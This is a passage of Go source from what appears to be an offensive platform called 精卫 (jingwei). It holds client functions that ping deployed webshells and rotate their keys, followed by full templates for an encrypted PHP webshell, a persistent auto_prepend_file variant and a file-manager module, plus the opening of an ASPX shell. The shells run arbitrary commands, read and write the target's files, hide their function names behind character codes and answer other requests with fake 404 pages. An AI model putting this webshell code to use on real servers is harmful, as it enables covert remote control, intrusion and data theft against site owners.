	req, err := p.v2Request(shellURL, shellWirePing())
	if err != nil {
		return false, err.Error()
	}
	resp := c.Do(ctx, req)
	if resp.Error != "" {
		return false, resp.Error
	}
	if resp.StatusCode >= 400 {
		return false, fmt.Sprintf("HTTP %d（认证失败或 shell 已失效）", resp.StatusCode)
	}
	if _, err := decodeShellResponse(p, resp.Body); err != nil {
		// 上传点不解析 PHP 时，回显是载荷源码本身——这跟「密钥不对」是两回事。
		if strings.EqualFold(strings.TrimSpace(p.Type), "php") {
			if note, ok := PHPSourceNote(resp.Body); ok {
				return false, note
			}
		}
		return false, v2AliveNote(resp.Body, err)
	}
	return true, "加密通道验证通过"
}

// v2AliveNote separates「这个文件不是精卫生成的载荷」from「密钥或壳不对」. A plain PHP
// file answers HTTP 200 with whatever it echoes, and that text never had a chance
// of being a v2 envelope — reporting "令牌版本不匹配（可能密钥不匹配）" sends the
// operator off to rotate a key on a file that is not a shell at all.
func v2AliveNote(body string, err error) string {
	t := strings.TrimSpace(body)
	raw, derr := base64.RawURLEncoding.DecodeString(t)
	if derr == nil && len(raw) >= shellV2GCMHeader+aes.BlockSize {
		// 长度与编码都对得上，才真的是协议层的问题（密钥、版本、重放窗口）。
		return err.Error()
	}
	preview := []rune(t)
	if len(preview) > 48 {
		preview = append(preview[:48], []rune("…")...)
	}
	return fmt.Sprintf("目标回显的不是加密 v2 协议报文（%d 字节：%q）——该文件很可能不是精卫生成的载荷；"+
		"要接管它，用 webshell_register 带 session_id + deploy_path，由平台把正确载荷写到该路径后再登记",
		len(t), string(preview))
}

// RotateShellKey asks the deployed shell to switch to newKey. The request is
// authenticated with the old key; the ack is encrypted with the new key, which
// proves the shell stored it.
func RotateShellKey(ctx context.Context, c *DeepClient, shellURL string, p ShellPayload, newKey []byte) error {
	if p.Protocol != ShellProtocolV2 {
		return errors.New("只有加密 v2 webshell 支持密钥轮换")
	}
	if len(newKey) != 32 {
		return errors.New("新密钥必须是 32 字节")
	}
	req, err := p.v2Request(shellURL, shellWireRotate(newKey))
	if err != nil {
		return err
	}
	resp := c.Do(ctx, req)
	if resp.Error != "" {
		return resp.transportErr()
	}
	if resp.StatusCode >= 400 {
		return fmt.Errorf("shell 返回 HTTP %d，密钥轮换失败", resp.StatusCode)
	}
	rotated := p
	rotated.Key = append([]byte{}, newKey...)
	// 旋转过渡期：壳在切换密钥的瞬间可能仍用旧密钥封回执（写入旁路文件与
	// 切换活动密钥之间有一小段窗口）。把旧密钥带上，让回执能被两把密钥中
	// 任意一把解开；这不会放宽时间戳/nonce 校验，也不会让错误密钥蒙混过关。
	rotated.PrevKey = append([]byte{}, p.Key...)
	if _, err := decodeShellResponse(rotated, resp.Body); err != nil {
		return fmt.Errorf("新密钥回执验证失败: %v", err)
	}
	return nil
}

const shellV2PHPTemplate = `<?php
class jw_K{private $c=array();function __construct($v=null){if(is_array($v)){$this->c=$v;}}function get($k,$d=null){return isset($this->c[$k])?$this->c[$k]:$d;}function set($k,$v){$this->c[$k]=$v;return $this;}function has($k){return isset($this->c[$k]);}function all(){return $this->c;}function merge($a){if(is_array($a)){$this->c=array_merge($this->c,$a);}return $this;}function clear(){$this->c=array();return $this;}function count(){return count($this->c);}function keys(){return array_keys($this->c);}function json(){return @json_encode($this->c);}}
class jw_R{public $code=200;public $msg='ok';public $data=null;function __construct($d=null,$c=200,$m='ok'){$this->data=$d;$this->code=$c;$this->msg=$m;}function ok($d){return new jw_R($d,200,'ok');}function err($m,$c=500){return new jw_R(null,$c,$m);}function out(){return array('code'=>$this->code,'msg'=>$this->msg,'data'=>$this->data);}}
function jw_g($c){return implode('',array_map('chr',$c));}
$jwE=jw_g(array(101,114,114,111,114,95,114,101,112,111,114,116,105,110,103));$jwE(0);
$jwT=jw_g(array(115,101,116,95,116,105,109,101,95,108,105,109,105,116));@$jwT(0);
$jw0 = base64_decode('{{KEY}}');
$jwC = '{{CARRIER}}';
$jwB = '{{BUILD}}';
$jwDir = rtrim(sys_get_temp_dir(), DIRECTORY_SEPARATOR);
$jwReplay = $jwDir . DIRECTORY_SEPARATOR . '.' . $jwB . '.r';
$jwOverride = $jwDir . DIRECTORY_SEPARATOR . '.' . $jwB . '.k';
function jw_b64d($s) { $s = strtr($s, '-_', '+/'); $r = strlen($s) % 4; if ($r) { $s .= str_repeat('=', $r == 1 ? 3 : 4 - $r); } return base64_decode($s, true); }
function jw_b64e($s) { return rtrim(strtr(base64_encode($s), '+/', '-_'), '='); }
function jw_rnd($n) { if (function_exists('random_bytes')) { return random_bytes($n); } return openssl_random_pseudo_bytes($n); }
function jw_wrap($c) { $t = (string)$c . ' 2>&1'; if (DIRECTORY_SEPARATOR !== '\\') { return $t; } $sh = getenv('COMSPEC'); if ($sh === false || $sh === '') { $sh = jw_g(array(99,109,100,46,101,120,101)); } $f = jw_g(array(47,99)); return $sh . ' ' . $f . ' ' . $t; }
function jw_no() { $f=jw_g(array(104,116,116,112,95,114,101,115,112,111,110,115,101,95,99,111,100,101));$f(404); header('Content-Type: text/html; charset=utf-8'); echo '<html><head><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>'; exit; }
function jw_open($k, $t) { $r = jw_b64d($t); if ($r === false || strlen($r) < 37 || ord($r[0]) !== 2) { return false; } $h = substr($r, 0, 21); $n = substr($r, 1, 12); $ts = unpack('N2', substr($r, 13, 8)); $tsv = $ts[1] * 4294967296 + $ts[2]; if (abs(time() - $tsv) > 300) { return false; } $ct = substr($r, 21); $tag = substr($ct, -16); $ct = substr($ct, 0, -16); $p = jw_g(array(111,112,101,110,115,115,108,95,100,101,99,114,121,112,116))($ct, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $n, $tag, $h); if ($p === false) { return false; } return $p; }
function jw_seal($k, $p) { $n = jw_rnd(12); $h = "\x02" . $n . pack('N2', 0, time()); $tag = ''; $ct = jw_g(array(111,112,101,110,115,115,108,95,101,110,99,114,121,112,116))($p, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $n, $tag, $h, 16); if ($ct === false) { return ''; } return jw_b64e($h . $ct . $tag); }
function jw_arg($p) { $a = explode('|', $p, 3); if (count($a) < 2) { return false; } return jw_b64d($a[1]); }
function jw_reply($k, $out) { $out = (string)$out; $f = '0'; if (strlen($out) >= 256 && function_exists('gzencode')) { $z = gzencode($out, 6); if ($z !== false) { $out = $z; $f = '1'; } } $d = jw_b64e($out); $pad = jw_b64e(jw_rnd(1 + (ord(jw_rnd(1)) % 24))); echo '{"code":0,"msg":"ok","data":"' . jw_seal($k, 'OK|' . $f . '|' . $d . '|' . $pad) . '"}'; }
function jw_seen($path, $token) { $fp = @fopen($path, 'c+'); if (!$fp) { return true; } if (!flock($fp, LOCK_EX)) { fclose($fp); return true; } $now = time(); $keep = array(); $data = stream_get_contents($fp); foreach (explode("\n", (string)$data) as $line) { $parts = explode(' ', trim($line)); if (count($parts) === 2 && $now - (int)$parts[1] < 600) { $keep[$parts[0]] = (int)$parts[1]; } } if (isset($keep[$token])) { flock($fp, LOCK_UN); fclose($fp); return true; } $keep[$token] = $now; $out = ''; foreach ($keep as $kk => $tt) { $out .= $kk . ' ' . $tt . "\n"; } ftruncate($fp, 0); rewind($fp); fwrite($fp, $out); fflush($fp); flock($fp, LOCK_UN); fclose($fp); return false; }
function jw_info() { $u = ''; if (function_exists('posix_getpwuid') && function_exists('posix_geteuid')) { $pw = @posix_getpwuid(@posix_geteuid()); if (is_array($pw) && isset($pw['name'])) { $u = (string)$pw['name']; } } if ($u === '') { $u = (string)@get_current_user(); } $j = @json_encode(array('os' => PHP_OS, 'sapi' => PHP_SAPI, 'php' => PHP_VERSION, 'file' => __FILE__, 'dir' => __DIR__, 'document_root' => isset($_SERVER['DOCUMENT_ROOT']) ? (string)$_SERVER['DOCUMENT_ROOT'] : '', 'script' => isset($_SERVER['SCRIPT_FILENAME']) ? (string)$_SERVER['SCRIPT_FILENAME'] : '', 'user_ini_filename' => (string)@ini_get('user_ini.filename'), 'user_ini_cache_ttl' => (int)@ini_get('user_ini.cache_ttl'), 'auto_prepend_file' => (string)@ini_get('auto_prepend_file'), 'open_basedir' => (string)@ini_get('open_basedir'), 'disable_functions' => (string)@ini_get('disable_functions'), 'server' => isset($_SERVER['SERVER_SOFTWARE']) ? (string)$_SERVER['SERVER_SOFTWARE'] : '', 'user' => $u, 'cwd' => (string)@getcwd(), 'tmp' => (string)@sys_get_temp_dir())); return $j === false ? '{}' : $j; }
{{PHP_FILE_SUPPORT}}
$jwK = $jw0;
if (is_file($jwOverride)) { $jwRaw = @file_get_contents($jwOverride); if ($jwRaw !== false) { $jwNew = base64_decode(trim($jwRaw), true); if ($jwNew !== false && strlen($jwNew) === 32) { $jwK = $jwNew; } } }
$jwToken = '';
if (strpos($jwC, 'X-') === 0) { $jwH = 'HTTP_' . strtoupper(str_replace('-', '_', $jwC)); if (isset($_SERVER[$jwH])) { $jwToken = $_SERVER[$jwH]; } }
if (!is_string($jwToken) || $jwToken === '') { if (isset($_POST[$jwC])) { $jwToken = $_POST[$jwC]; } elseif (isset($_GET[$jwC])) { $jwToken = $_GET[$jwC]; } }
if (!is_string($jwToken) || $jwToken === '') { $jwRawIn = @file_get_contents('php://input'); if ($jwRawIn !== false && $jwRawIn !== '') { $jwJ = @json_decode($jwRawIn, true); if (is_array($jwJ) && isset($jwJ[$jwC]) && is_string($jwJ[$jwC])) { $jwToken = $jwJ[$jwC]; } } }
if (!is_string($jwToken) || $jwToken === '') { jw_no(); }
$jwP = jw_open($jwK, $jwToken);
if ($jwP === false || jw_seen($jwReplay, $jwToken)) { jw_no(); }
$jwOp = substr($jwP, 0, 1);
if ($jwOp === 'P') { jw_reply($jwK, ''); exit; }
if ($jwOp === 'I') { jw_reply($jwK, jw_info()); exit; }
if ($jwOp === 'E') { $jwCmd = jw_arg($jwP); if ($jwCmd === false) { jw_no(); } $jwFull = jw_wrap($jwCmd); $jwX=jw_g(array(115,104,101,108,108,95,101,120,101,99));$jwOut = @$jwX($jwFull); if ($jwOut === null) { $jwOut = ''; } jw_reply($jwK, $jwOut); exit; }
if ($jwOp === 'F') { jw_fs_dispatch($jwK, $jwP); exit; }
if ($jwOp === 'D') { $jwOk = @unlink(__FILE__); @unlink($jwOverride); @unlink($jwReplay); jw_reply($jwK, $jwOk ? '__JWDEL_OK__' : '__JWDEL_FAIL__'); exit; }
if ($jwOp === 'R') { $jwNk = jw_arg($jwP); if ($jwNk === false || strlen($jwNk) !== 32) { jw_no(); } @file_put_contents($jwOverride, base64_encode($jwNk), LOCK_EX); @chmod($jwOverride, 0600); $jwSelf = @file_get_contents(__FILE__); if ($jwSelf !== false) { $jwPatched = str_replace(base64_encode($jw0), base64_encode($jwNk), $jwSelf); if ($jwPatched !== $jwSelf) { @file_put_contents(__FILE__, $jwPatched, LOCK_EX); } } jw_reply($jwNk, ''); exit; }
jw_no();
?>`

// shellV2PHPPersistTemplate is the auto_prepend_file variant: non-protocol
// requests restore the previous error_reporting level and return, so the real
// script renders normally. Only requests carrying the keyed carrier are
// answered and exit. It must not emit anything or change request-wide settings
// on the pass-through path.
const shellV2PHPPersistTemplate = `<?php
(static function () {
function jw_g($c){return implode('',array_map('chr',$c));}
$jwEr = error_reporting(0);
$jw0 = base64_decode('{{KEY}}');
$jwC = '{{CARRIER}}';
$jwB = '{{BUILD}}';
$jwDir = rtrim(sys_get_temp_dir(), DIRECTORY_SEPARATOR);
$jwReplay = $jwDir . DIRECTORY_SEPARATOR . '.' . $jwB . '.r';
$jwOverride = $jwDir . DIRECTORY_SEPARATOR . '.' . $jwB . '.k';
function jw_b64d($s) { $s = strtr($s, '-_', '+/'); $r = strlen($s) % 4; if ($r) { $s .= str_repeat('=', $r == 1 ? 3 : 4 - $r); } return base64_decode($s, true); }
function jw_b64e($s) { return rtrim(strtr(base64_encode($s), '+/', '-_'), '='); }
function jw_rnd($n) { if (function_exists('random_bytes')) { return random_bytes($n); } return openssl_random_pseudo_bytes($n); }
function jw_wrap($c) { $t = (string)$c . ' 2>&1'; if (DIRECTORY_SEPARATOR !== '\\') { return $t; } $sh = getenv('COMSPEC'); if ($sh === false || $sh === '') { $sh = jw_g(array(99,109,100,46,101,120,101)); } $f = jw_g(array(47,99)); return $sh . ' ' . $f . ' ' . $t; }
function jw_open($k, $t) { $r = jw_b64d($t); if ($r === false || strlen($r) < 37 || ord($r[0]) !== 2) { return false; } $h = substr($r, 0, 21); $n = substr($r, 1, 12); $ts = unpack('N2', substr($r, 13, 8)); $tsv = $ts[1] * 4294967296 + $ts[2]; if (abs(time() - $tsv) > 300) { return false; } $ct = substr($r, 21); $tag = substr($ct, -16); $ct = substr($ct, 0, -16); $p = @openssl_decrypt($ct, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $n, $tag, $h); if ($p === false) { return false; } return $p; }
function jw_seal($k, $p) { $n = jw_rnd(12); $h = "\x02" . $n . pack('N2', 0, time()); $tag = ''; $ct = @openssl_encrypt($p, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $n, $tag, $h, 16); if ($ct === false) { return ''; } return jw_b64e($h . $ct . $tag); }
function jw_arg($p) { $a = explode('|', $p, 3); if (count($a) < 2) { return false; } return jw_b64d($a[1]); }
function jw_reply($k, $out) { $out = (string)$out; $f = '0'; if (strlen($out) >= 256 && function_exists('gzencode')) { $z = gzencode($out, 6); if ($z !== false) { $out = $z; $f = '1'; } } $d = jw_b64e($out); $pad = jw_b64e(jw_rnd(1 + (ord(jw_rnd(1)) % 24))); echo '{"code":0,"msg":"ok","data":"' . jw_seal($k, 'OK|' . $f . '|' . $d . '|' . $pad) . '"}'; }
function jw_seen($path, $token) { $fp = @fopen($path, 'c+'); if (!$fp) { return true; } if (!flock($fp, LOCK_EX)) { fclose($fp); return true; } $now = time(); $keep = array(); $data = stream_get_contents($fp); foreach (explode("\n", (string)$data) as $line) { $parts = explode(' ', trim($line)); if (count($parts) === 2 && $now - (int)$parts[1] < 600) { $keep[$parts[0]] = (int)$parts[1]; } } if (isset($keep[$token])) { flock($fp, LOCK_UN); fclose($fp); return true; } $keep[$token] = $now; $out = ''; foreach ($keep as $kk => $tt) { $out .= $kk . ' ' . $tt . "\n"; } ftruncate($fp, 0); rewind($fp); fwrite($fp, $out); fflush($fp); flock($fp, LOCK_UN); fclose($fp); return false; }
function jw_info() { $u = ''; if (function_exists('posix_getpwuid') && function_exists('posix_geteuid')) { $pw = @posix_getpwuid(@posix_geteuid()); if (is_array($pw) && isset($pw['name'])) { $u = (string)$pw['name']; } } if ($u === '') { $u = (string)@get_current_user(); } $j = @json_encode(array('os' => PHP_OS, 'sapi' => PHP_SAPI, 'php' => PHP_VERSION, 'file' => __FILE__, 'dir' => __DIR__, 'document_root' => isset($_SERVER['DOCUMENT_ROOT']) ? (string)$_SERVER['DOCUMENT_ROOT'] : '', 'script' => isset($_SERVER['SCRIPT_FILENAME']) ? (string)$_SERVER['SCRIPT_FILENAME'] : '', 'user_ini_filename' => (string)@ini_get('user_ini.filename'), 'user_ini_cache_ttl' => (int)@ini_get('user_ini.cache_ttl'), 'auto_prepend_file' => (string)@ini_get('auto_prepend_file'), 'open_basedir' => (string)@ini_get('open_basedir'), 'disable_functions' => (string)@ini_get('disable_functions'), 'server' => isset($_SERVER['SERVER_SOFTWARE']) ? (string)$_SERVER['SERVER_SOFTWARE'] : '', 'user' => $u, 'cwd' => (string)@getcwd(), 'tmp' => (string)@sys_get_temp_dir())); return $j === false ? '{}' : $j; }
{{PHP_FILE_SUPPORT}}
$jwK = $jw0;
if (is_file($jwOverride)) { $jwRaw = @file_get_contents($jwOverride); if ($jwRaw !== false) { $jwNew = base64_decode(trim($jwRaw), true); if ($jwNew !== false && strlen($jwNew) === 32) { $jwK = $jwNew; } } }
$jwToken = '';
if (strpos($jwC, 'X-') === 0) { $jwH = 'HTTP_' . strtoupper(str_replace('-', '_', $jwC)); if (isset($_SERVER[$jwH])) { $jwToken = $_SERVER[$jwH]; } }
if (!is_string($jwToken) || $jwToken === '') { if (isset($_POST[$jwC])) { $jwToken = $_POST[$jwC]; } elseif (isset($_GET[$jwC])) { $jwToken = $_GET[$jwC]; } }
if (!is_string($jwToken) || $jwToken === '') { $jwRawIn = @file_get_contents('php://input'); if ($jwRawIn !== false && $jwRawIn !== '') { $jwJ = @json_decode($jwRawIn, true); if (is_array($jwJ) && isset($jwJ[$jwC]) && is_string($jwJ[$jwC])) { $jwToken = $jwJ[$jwC]; } } }
if (!is_string($jwToken) || $jwToken === '') { error_reporting($jwEr); return; }
$jwP = jw_open($jwK, $jwToken);
if ($jwP === false || jw_seen($jwReplay, $jwToken)) { error_reporting($jwEr); return; }
$jwOp = substr($jwP, 0, 1);
if ($jwOp === 'P') { jw_reply($jwK, ''); exit; }
if ($jwOp === 'I') { jw_reply($jwK, jw_info()); exit; }
if ($jwOp === 'E') { $jwCmd = jw_arg($jwP); if ($jwCmd === false) { error_reporting($jwEr); return; } @set_time_limit(0); $jwFull = jw_wrap($jwCmd); $jwX=jw_g(array(115,104,101,108,108,95,101,120,101,99));$jwOut = @$jwX($jwFull); if ($jwOut === null) { $jwOut = ''; } jw_reply($jwK, $jwOut); exit; }
if ($jwOp === 'F') { jw_fs_dispatch($jwK, $jwP); exit; }
if ($jwOp === 'D') { $jwOk = @unlink(__FILE__); @unlink($jwOverride); @unlink($jwReplay); jw_reply($jwK, $jwOk ? '__JWDEL_OK__' : '__JWDEL_FAIL__'); exit; }
if ($jwOp === 'R') { $jwNk = jw_arg($jwP); if ($jwNk === false || strlen($jwNk) !== 32) { error_reporting($jwEr); return; } @file_put_contents($jwOverride, base64_encode($jwNk), LOCK_EX); @chmod($jwOverride, 0600); $jwSelf = @file_get_contents(__FILE__); if ($jwSelf !== false) { $jwPatched = str_replace(base64_encode($jw0), base64_encode($jwNk), $jwSelf); if ($jwPatched !== $jwSelf) { @file_put_contents(__FILE__, $jwPatched, LOCK_EX); } } jw_reply($jwNk, ''); exit; }
error_reporting($jwEr);
})();
?>`

// shellV2PHPFileSupport implements the optional file-manager op (F) shared by
// the standalone PHP shell and the prepend variant. It is injected before
// identifier polymorphism so every helper name is randomized with the rest of
// the payload. Paths and payloads travel base64-encoded inside the encrypted
// envelope; the deployed shell file itself is protected from modification so a
// file-manager mistake cannot brick the channel.
const shellV2PHPFileSupport = `function jw_fs_err($m) { return 'ERR' . "\n" . jw_b64e($m); }
function jw_fs_arg($a, $i) { if (!isset($a[$i])) { return ''; } $v = jw_b64d($a[$i]); return $v === false ? '' : $v; }
function jw_fs_num($a, $i) { return isset($a[$i]) ? (int)$a[$i] : 0; }
function jw_fs_abs($p) { if ($p === '') { $p = (string)@getcwd(); } return @realpath($p); }
function jw_fs_parent($abs) { $p = @dirname($abs); return ($p === '' || $p === '.' || $p === $abs) ? $abs : $p; }
function jw_fs_self($abs) { $s = @realpath(__FILE__); return $s !== false && $abs !== false && $abs === $s; }
function jw_fs_root($abs) { $p = rtrim(str_replace('\\', '/', $abs), '/'); return $p === '' || preg_match('/^[A-Za-z]:$/', $p) === 1; }
function jw_fs_type($full) { if (@is_dir($full)) { return 'd'; } if (@is_file($full)) { return 'f'; } if (@is_link($full)) { return 'l'; } return 'o'; }
function jw_fs_mode($full) { $m = @fileperms($full); return $m === false ? '-' : sprintf('%04o', $m & 07777); }
function jw_fs_cmp($a, $b) { $da = $a['t'] === 'd' ? 0 : 1; $db = $b['t'] === 'd' ? 0 : 1; if ($da !== $db) { return $da - $db; } return strcasecmp($a['n'], $b['n']); }
function jw_fs_list($p) { $abs = jw_fs_abs($p); if ($abs === false || !@is_dir($abs)) { return jw_fs_err('not a directory'); } $names = @scandir($abs); if ($names === false) { return jw_fs_err('permission denied'); } $items = array(); foreach ($names as $n) { if ($n === '.' || $n === '..') { continue; } $full = $abs . DIRECTORY_SEPARATOR . $n; $t = jw_fs_type($full); $s = 0; if ($t !== 'd') { $s = @filesize($full); if ($s === false) { $s = 0; } } $mt = @filemtime($full); $items[] = array('n' => $n, 't' => $t, 's' => (int)$s, 'm' => $mt === false ? 0 : (int)$mt, 'o' => jw_fs_mode($full)); } usort($items, 'jw_fs_cmp'); $trunc = 0; if (count($items) > 3000) { $items = array_slice($items, 0, 3000); $trunc = 1; } $out = 'LIST' . "\n" . jw_b64e($abs) . "\n" . jw_b64e(jw_fs_parent($abs)) . "\n" . count($items) . "\n" . $trunc; foreach ($items as $it) { $out .= "\n" . jw_b64e($it['n']) . "\t" . $it['t'] . "\t" . $it['s'] . "\t" . $it['m'] . "\t" . $it['o']; } return $out; }
function jw_fs_read($p, $off, $len) { if ($off < 0) { $off = 0; } if ($len < 0) { $len = 0; } if ($len > 1048576) { $len = 1048576; } $abs = jw_fs_abs($p); if ($abs === false || !@is_file($abs)) { return jw_fs_err('not a file'); } $size = @filesize($abs); if ($size === false) { return jw_fs_err('stat failed'); } if ($off > $size) { $off = $size; } $fp = @fopen($abs, 'rb'); if (!$fp) { return jw_fs_err('permission denied'); } if ($off > 0 && @fseek($fp, $off) !== 0) { @fclose($fp); return jw_fs_err('seek failed'); } $data = ''; $want = $len; while ($want > 0 && !feof($fp)) { $chunk = @fread($fp, $want > 65536 ? 65536 : $want); if ($chunk === false || $chunk === '') { break; } $data .= $chunk; $want -= strlen($chunk); } @fclose($fp); $eof = ($off + strlen($data)) >= $size ? 1 : 0; return 'DATA' . "\n" . jw_b64e($abs) . "\n" . $off . "\n" . $size . "\n" . $eof . "\n" . jw_b64e($data); }
function jw_fs_write($p, $off, $start, $data) { if ($p === '' || strpos($p, "\0") !== false) { return jw_fs_err('invalid path'); } if ($off < 0) { $off = 0; } $abs = jw_fs_abs($p); if ($abs === false) { $dir = @realpath(@dirname($p)); if ($dir === false) { return jw_fs_err('parent not found'); } $abs = $dir . DIRECTORY_SEPARATOR . @basename($p); } if (jw_fs_self($abs)) { return jw_fs_err('shell file is protected'); } if (@is_dir($abs)) { return jw_fs_err('is a directory'); } $fp = @fopen($abs, $start ? 'wb' : 'c+b'); if (!$fp) { return jw_fs_err('permission denied'); } if ($start) { @ftruncate($fp, 0); } if ($off > 0 && @fseek($fp, $off) !== 0) { @fclose($fp); return jw_fs_err('seek failed'); } $written = 0; $total = strlen($data); $ok = true; while ($written < $total) { $n = @fwrite($fp, substr($data, $written)); if ($n === false || $n === 0) { $ok = false; break; } $written += $n; } @fflush($fp); @fclose($fp); if (!$ok) { return jw_fs_err('write failed'); } @clearstatcache(true, $abs); $size = @filesize($abs); if ($size === false) { $size = $off + $written; } return 'WROTE' . "\n" . jw_b64e($abs) . "\n" . $off . "\n" . $written . "\n" . $size; }
function jw_fs_rm($p, $rec) { if (@is_link($p) || @is_file($p)) { return @unlink($p); } if (!@is_dir($p)) { return false; } if (!$rec) { return @rmdir($p); } $names = @scandir($p); if ($names === false) { return false; } foreach ($names as $n) { if ($n === '.' || $n === '..') { continue; } if (!jw_fs_rm($p . DIRECTORY_SEPARATOR . $n, true)) { return false; } } return @rmdir($p); }
function jw_fs_delete($p, $rec) { $abs = jw_fs_abs($p); if ($abs === false) { return jw_fs_err('not found'); } if (jw_fs_root($abs)) { return jw_fs_err('refuse to delete root'); } if (jw_fs_self($abs)) { return jw_fs_err('shell file is protected'); } if (!jw_fs_rm($abs, $rec)) { return jw_fs_err('delete failed'); } return 'OK' . "\n" . jw_b64e($abs); }
function jw_fs_rename($src, $dst) { if ($src === '' || $dst === '' || strpos($src, "\0") !== false || strpos($dst, "\0") !== false) { return jw_fs_err('invalid path'); } $a = jw_fs_abs($src); if ($a === false) { return jw_fs_err('source not found'); } if (jw_fs_self($a)) { return jw_fs_err('shell file is protected'); } $b = jw_fs_abs($dst); if ($b === false) { $dir = @realpath(@dirname($dst)); if ($dir === false) { return jw_fs_err('target dir not found'); } $b = $dir . DIRECTORY_SEPARATOR . @basename($dst); } if (jw_fs_self($b)) { return jw_fs_err('shell file is protected'); } if (@file_exists($b)) { return jw_fs_err('target exists'); } if (!@rename($a, $b)) { return jw_fs_err('rename failed'); } return 'OK' . "\n" . jw_b64e($b); }
function jw_fs_mkdir($p) { if ($p === '' || strpos($p, "\0") !== false) { return jw_fs_err('invalid path'); } if (@is_dir($p)) { $abs = jw_fs_abs($p); return 'OK' . "\n" . jw_b64e($abs === false ? $p : $abs); } if (!@mkdir($p, 0755, true)) { return jw_fs_err('mkdir failed'); } $abs = jw_fs_abs($p); return 'OK' . "\n" . jw_b64e($abs === false ? $p : $abs); }
function jw_fs_chmod($p, $mode) { $abs = jw_fs_abs($p); if ($abs === false) { return jw_fs_err('not found'); } if (jw_fs_self($abs)) { return jw_fs_err('shell file is protected'); } if (!preg_match('/^[0-7]{3,4}$/', $mode)) { return jw_fs_err('invalid mode'); } $m = intval($mode, 8); if ($m < 0 || $m > 07777) { return jw_fs_err('invalid mode'); } if (!@chmod($abs, $m)) { return jw_fs_err('chmod failed'); } return 'OK' . "\n" . jw_b64e($abs); }
function jw_fs_dispatch($k, $p) { $raw = jw_arg($p); if ($raw === false) { jw_reply($k, jw_fs_err('bad request')); return; } $a = explode("\n", $raw); $act = isset($a[0]) ? $a[0] : ''; $out = jw_fs_err('unknown action'); if ($act === 'list') { $out = jw_fs_list(jw_fs_arg($a, 1)); } elseif ($act === 'read') { $out = jw_fs_read(jw_fs_arg($a, 1), jw_fs_num($a, 2), jw_fs_num($a, 3)); } elseif ($act === 'write') { $out = jw_fs_write(jw_fs_arg($a, 1), jw_fs_num($a, 2), jw_fs_num($a, 3) === 1, jw_fs_arg($a, 4)); } elseif ($act === 'delete') { $out = jw_fs_delete(jw_fs_arg($a, 1), jw_fs_num($a, 2) === 1); } elseif ($act === 'rename') { $out = jw_fs_rename(jw_fs_arg($a, 1), jw_fs_arg($a, 2)); } elseif ($act === 'mkdir') { $out = jw_fs_mkdir(jw_fs_arg($a, 1)); } elseif ($act === 'chmod') { $out = jw_fs_chmod(jw_fs_arg($a, 1), jw_fs_arg($a, 2)); } jw_reply($k, $out); }
`

const shellV2ASPXTemplate = `<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.IO.Compression" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Security.Cryptography" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Web.Caching" %>
<script runat="server">
static readonly byte[] JW0 = Convert.FromBase64String("{{KEY}}");
static readonly string JWC = "{{CARRIER}}";
static readonly string JWF = ".{{BUILD}}.k";
static byte[] JWKEY = JW0;
static string JWB64E(byte[] b) { return Convert.ToBase64String(b).TrimEnd('=').Replace('+', '-').Replace('/', '_'); }
static byte[] JWB64D(string s) { s = s.Replace('-', '+').Replace('_', '/'); if (s.Length % 4 == 2) { s += "=="; } else if (s.Length % 4 == 3) { s += "="; } try { return Convert.FromBase64String(s); } catch { return null; } }
static byte[] JWH(byte[] key, string label) { using (HMACSHA256 h = new HMACSHA256(key)) { return h.ComputeHash(Encoding.UTF8.GetBytes(label)); } }
static byte[] JWCat(params byte[][] parts) { int n = 0; for (int i = 0; i < parts.Length; i++) { n += parts[i].Length; } byte[] o = new byte[n]; int p = 0; for (int i = 0; i < parts.Length; i++) { Buffer.BlockCopy(parts[i], 0, o, p, parts[i].Length); p += parts[i].Length; } return o; }
static long JWNow() { return (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds; }
static byte[] JWTS(long ts) { byte[] b = BitConverter.GetBytes(ts); if (BitConverter.IsLittleEndian) { Array.Reverse(b); } return b; }
static bool JWFE(byte[] a, byte[] b) { if (a.Length != b.Length) { return false; } int d = 0; for (int i = 0; i < a.Length; i++) { d |= a[i] ^ b[i]; } return d == 0; }
static string JWSeal(byte[] master, string plain) {
  byte[] enc = JWH(master, "jingwei-webshell-v2/enc");
  byte[] mac = JWH(master, "jingwei-webshell-v2/mac");
  byte[] iv = new byte[16];
  using (RandomNumberGenerator r = RandomNumberGenerator.Create()) { r.GetBytes(iv); }
  byte[] pt = Encoding.UTF8.GetBytes(plain);
  byte[] ct;
  using (Aes aes = Aes.Create()) { aes.Key = enc; aes.IV = iv; aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.PKCS7; using (ICryptoTransform t = aes.CreateEncryptor()) { ct = t.TransformFinalBlock(pt, 0, pt.Length); } }
  byte[] head = JWCat(new byte[] { 2 }, iv, JWTS(JWNow()));
  byte[] body = JWCat(head, ct);
  byte[] tag;
  using (HMACSHA256 h = new HMACSHA256(mac)) { tag = h.ComputeHash(body); }
  return JWB64E(JWCat(body, tag));
}
static byte[] JWOpen(byte[] master, string token) {
  byte[] raw = JWB64D(token);
  if (raw == null || raw.Length < 73 || raw[0] != 2) { return null; }
  byte[] enc = JWH(master, "jingwei-webshell-v2/enc");
  byte[] mac = JWH(master, "jingwei-webshell-v2/mac");
  byte[] body = new byte[raw.Length - 32];
  Array.Copy(raw, body, body.Length);
  byte[] tag = new byte[32];
  Array.Copy(raw, body.Length, tag, 0, 32);
  byte[] want;
  using (HMACSHA256 h = new HMACSHA256(mac)) { want = h.ComputeHash(body); }
  if (!JWFE(tag, want)) { return null; }
  long ts = 0;
  for (int i = 13; i < 21; i++) { ts = (ts << 8) | (long)(body[i] & 0xff); }
  if (Math.Abs(JWNow() - ts) > 300) { return null; }
  byte[] iv = new byte[16];
  Array.Copy(body, 1, iv, 0, 16);
  byte[] ct = new byte[body.Length - 25];
  Array.Copy(body, 25, ct, 0, ct.Length);
  try {
